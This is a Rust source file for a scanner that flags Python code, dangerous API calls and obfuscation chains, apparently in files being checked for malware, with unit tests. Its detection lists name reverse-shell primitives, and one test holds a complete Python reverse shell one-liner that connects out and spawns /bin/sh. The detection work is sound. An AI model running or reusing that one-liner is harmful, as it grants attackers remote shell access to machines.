//! Built-in Python code and obfuscation scanner.

use super::util;
use super::{magic, FileContext, Finding, Scanner};

// Python shebang markers (matched case-insensitively on lowercased data).
const SHEBANGS: &[&[u8]] = &[
    b"#!/usr/bin/env python",
    b"#!/usr/bin/python",
    b"#!/bin/python",
    b"#!/usr/local/bin/python",
];

// Strong Python-specific import/module patterns.
const IMPORT_PATTERNS: &[&[u8]] = &[
    b"import os",
    b"import sys",
    b"import subprocess",
    b"import socket",
    b"import base64",
    b"import codecs",
    b"import marshal",
    b"import pickle",
    b"import binascii",
    b"import pty",
    b"import ctypes",
    b"import urllib",
    b"import requests",
    b"import paramiko",
    b"from os import",
    b"from subprocess import",
    b"from socket import",
    b"from base64 import",
    b"from codecs import",
    b"from urllib",
    b"import socket,",
    b"import os,",
    b"import subprocess,",
];

// Dangerous Python API patterns and their finding token names.
const DANGEROUS_PATTERNS: &[(&str, &[u8])] = &[
    ("os_system", b"os.system("),
    ("os_popen", b"os.popen("),
    ("os_exec", b"os.exec"),
    ("os_dup2", b"os.dup2("),
    ("os_fork", b"os.fork("),
    ("subprocess", b"subprocess."),
    ("socket", b"socket.socket("),
    ("pty_spawn", b"pty.spawn("),
    ("eval", b"eval("),
    ("exec", b"exec("),
    ("compile", b"compile("),
    ("base64_decode", b"base64.b64decode("),
    ("b64decode", b"b64decode("),
    ("decodebytes", b"base64.decodebytes("),
    ("codecs_decode", b"codecs.decode("),
    ("zlib_decompress", b"zlib.decompress("),
    ("gzip_decompress", b"gzip.decompress("),
    ("bytes_fromhex", b"bytes.fromhex("),
    ("bytearray_fromhex", b"bytearray.fromhex("),
    ("unhexlify", b"binascii.unhexlify("),
    ("a2b_base64", b"binascii.a2b_base64("),
    ("marshal_loads", b"marshal.loads("),
    ("pickle_loads", b"pickle.loads("),
    ("dunder_import", b"__import__("),
    ("dunder_builtins", b"__builtins__"),
    ("sys_modules", b"sys.modules"),
    ("urllib", b"urllib.request"),
    ("requests", b"requests.get("),
    ("requests_post", b"requests.post("),
    ("http_client", b"http.client"),
    ("ftplib", b"ftplib."),
    ("paramiko", b"paramiko."),
];

// Decode/obfuscation primitives paired with exec/eval.
const DECODE_PATTERNS: &[&[u8]] = &[
    b"base64.b64decode(",
    b"b64decode(",
    b"decodebytes(",
    b"codecs.decode(",
    b"zlib.decompress(",
    b"gzip.decompress(",
    b"bytes.fromhex(",
    b"bytearray.fromhex(",
    b"binascii.unhexlify(",
    b"binascii.a2b_base64(",
    b"marshal.loads(",
    b"pickle.loads(",
];

// Code-execution primitives used for obfuscation chains.
const EXEC_PATTERNS: &[&[u8]] = &[b"eval(", b"exec(", b"compile(", b"__import__("];

// Python scanner implementation.
pub struct PythonScanner;

impl Scanner for PythonScanner {
    // Scanner identifier used in config.
    fn name(&self) -> &'static str {
        "python"
    }

    // Inspect bytes for Python syntax, shebang, dangerous APIs, and obfuscation.
    fn scan(&self, _ctx: &FileContext, data: &[u8]) -> Vec<Finding> {
        // Lowercase once for case-insensitive matching.
        let lower = data.to_ascii_lowercase();
        let mut findings: Vec<Finding> = Vec::new();
        let mut add = |code: &str| {
            // Keep findings unique per scanner.
            if !findings.iter().any(|f| f.code == code) {
                findings.push(Finding {
                    scanner: "python",
                    code: code.to_string(),
                });
            }
        };

        // Shebang is direct evidence of a Python script.
        let shebang = util::contains_any(&lower, SHEBANGS);
        if shebang {
            add("python_shebang");
        }

        // Collect lightweight syntax signals from lines.
        let mut has_import = util::contains_any(&lower, IMPORT_PATTERNS);
        let mut has_def = false;
        let mut has_control = false;
        for raw_line in lower.split(|b| *b == b'\n') {
            let line = util::trim_ascii_start(raw_line);
            // Python function/class definitions end with a colon.
            if (line.starts_with(b"def ") || line.starts_with(b"class ")) && line.contains(&b':') {
                has_def = true;
            }
            // Python-specific block/control keywords at line start.
            if line.starts_with(b"elif ")
                || line.starts_with(b"except ")
                || line == b"try:"
                || line == b"finally:"
                || line.starts_with(b"return ")
                || line.starts_with(b"yield ")
                || line.starts_with(b"lambda ")
                || line.starts_with(b"with ")
                || line.starts_with(b"raise ")
                || line.starts_with(b"import ")
                || line.starts_with(b"from ")
            {
                has_control = true;
            }
            // import/from lines strengthen the import signal.
            if line.starts_with(b"import ") || line.starts_with(b"from ") {
                has_import = true;
            }
        }

        // Main guard is uniquely Python.
        let has_main =
            util::contains(&lower, b"if __name__") && util::contains(&lower, b"__main__");

        // Dangerous Python APIs found in the content.
        let mut dangerous_hits: Vec<&'static str> = Vec::new();
        for (name, pattern) in DANGEROUS_PATTERNS {
            if util::contains(&lower, pattern) {
                dangerous_hits.push(name);
            }
        }

        // Strong Python-only API/system patterns can stand alone.
        let strong_api = dangerous_hits.iter().any(|name| {
            matches!(
                *name,
                "os_system"
                    | "os_popen"
                    | "subprocess"
                    | "socket"
                    | "pty_spawn"
                    | "base64_decode"
                    | "b64decode"
                    | "decodebytes"
                    | "codecs_decode"
                    | "bytes_fromhex"
                    | "bytearray_fromhex"
                    | "marshal_loads"
                    | "pickle_loads"
                    | "dunder_import"
            )
        });

        // Obfuscation chain: decode/hex/marshal combined with execution.
        let has_decode = util::contains_any(&lower, DECODE_PATTERNS);
        let has_exec = util::contains_any(&lower, EXEC_PATTERNS);
        let hex_escapes = util::hex_escape_count(data);
        let chr_count = util::count_occurrences(&lower, b"chr(", 8);
        let long_b64 = util::longest_base64_run(data) >= 80;
        let obfuscated = (has_exec && (has_decode || hex_escapes >= 4 || chr_count >= 4))
            || (has_decode && long_b64);

        // Count distinct syntax categories for non-obfuscated Python scripts.
        let mut categories = 0;
        if has_import {
            categories += 1;
        }
        if has_def {
            categories += 1;
        }
        if has_control {
            categories += 1;
        }
        if has_main {
            categories += 1;
        }
        let code_detected = shebang || strong_api || obfuscated || categories >= 2;

        // Emit code and obfuscation findings only with Python evidence.
        if !shebang && code_detected {
            add("python_code");
        }
        if obfuscated {
            add("python_obfuscated");
        }

        // Emit dangerous API tokens only when Python code is present.
        let has_dangerous = !dangerous_hits.is_empty();
        if code_detected {
            for name in &dangerous_hits {
                add(&format!("dangerous_python_token:{name}"));
            }
            if chr_count >= 4 {
                add("dangerous_python_token:chr_chain");
            }
            if hex_escapes >= 4 {
                add("dangerous_python_token:hex_escapes");
            }
            if long_b64 && has_decode {
                add("dangerous_python_token:long_base64");
            }
        }

        // Flag executable Python embedded inside a recognized image.
        let kind = magic::sniff(data);
        if magic::is_image(kind) && (shebang || code_detected || has_dangerous) {
            add("image_polyglot");
        }

        findings
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    // Scanner test helper context.
    fn ctx() -> FileContext {
        FileContext {
            path: PathBuf::from("/test/file"),
            size: 0,
        }
    }

    // Run Python scanner and return finding codes.
    fn scan(data: &[u8]) -> Vec<String> {
        PythonScanner
            .scan(&ctx(), data)
            .into_iter()
            .map(|f| f.code)
            .collect()
    }

    #[test]
    fn flags_shebang_and_script() {
        // Shebang and normal Python syntax are detected.
        let codes = scan(b"#!/usr/bin/env python3\nimport os\nprint(os.getcwd())\n");
        assert!(codes.contains(&"python_shebang".to_string()));
        assert!(!codes.contains(&"dangerous_python_token:os_system".to_string()));
    }

    #[test]
    fn flags_python_reverse_shell_patterns() {
        // Common Python reverse shell one-liner is caught without shebang.
        let data = b"import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('1.2.3.4',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])";
        let codes = scan(data);
        assert!(codes.contains(&"python_code".to_string()));
        assert!(codes.contains(&"dangerous_python_token:socket".to_string()));
        assert!(codes.contains(&"dangerous_python_token:os_dup2".to_string()));
        assert!(codes.contains(&"dangerous_python_token:subprocess".to_string()));
    }

    #[test]
    fn flags_obfuscated_base64_exec_chain() {
        // base64 decode + exec/__import__ is flagged as obfuscated Python.
        let data = b"exec(__import__('base64').b64decode('cHJpbnQoMSk='))";
        let codes = scan(data);
        assert!(codes.contains(&"python_code".to_string()));
        assert!(codes.contains(&"python_obfuscated".to_string()));
        assert!(codes.contains(&"dangerous_python_token:dunder_import".to_string()));
        assert!(codes.contains(&"dangerous_python_token:b64decode".to_string()));
    }

    #[test]
    fn flags_hex_and_chr_obfuscation() {
        // Hex bytes + exec and chr chains + eval are detected.
        let hex_data = b"exec(bytes.fromhex('657865632831)')";
        let hex_codes = scan(hex_data);
        assert!(hex_codes.contains(&"python_obfuscated".to_string()));
        let chr_data = b"eval(chr(49)+chr(43)+chr(50)+chr(51))";
        let chr_codes = scan(chr_data);
        assert!(chr_codes.contains(&"python_obfuscated".to_string()));
        assert!(chr_codes.contains(&"dangerous_python_token:chr_chain".to_string()));
    }

    #[test]
    fn flags_benign_python_code() {
        // Normal multi-statement Python script still counts as Python code.
        let codes = scan(b"def add(a, b):\n    return a + b\n\nprint(add(1, 2))\n");
        assert!(codes.contains(&"python_code".to_string()));
    }

    #[test]
    fn flags_python_inside_image() {
        // PNG header plus Python shell is flagged as an image polyglot.
        let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
        png.extend_from_slice(b"import os\nos.system('id')\n");
        let codes = scan(&png);
        assert!(codes.contains(&"python_code".to_string()));
        assert!(codes.contains(&"image_polyglot".to_string()));
    }

    #[test]
    fn ignores_plain_text_and_binary_noise() {
        // Plain prose and random binary do not trigger Python detection.
        assert!(scan(b"hello world, this is a normal text file").is_empty());
        assert!(scan(&[0x00, 0xff, 0x10, 0x88, 0x01, 0x02]).is_empty());
        let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
        jpeg.extend_from_slice(b"print hello");
        assert!(scan(&jpeg).is_empty());
    }

    #[test]
    fn scanner_name_is_python() {
        // Trait name matches config key.
        assert_eq!(PythonScanner.name(), "python");
    }
}
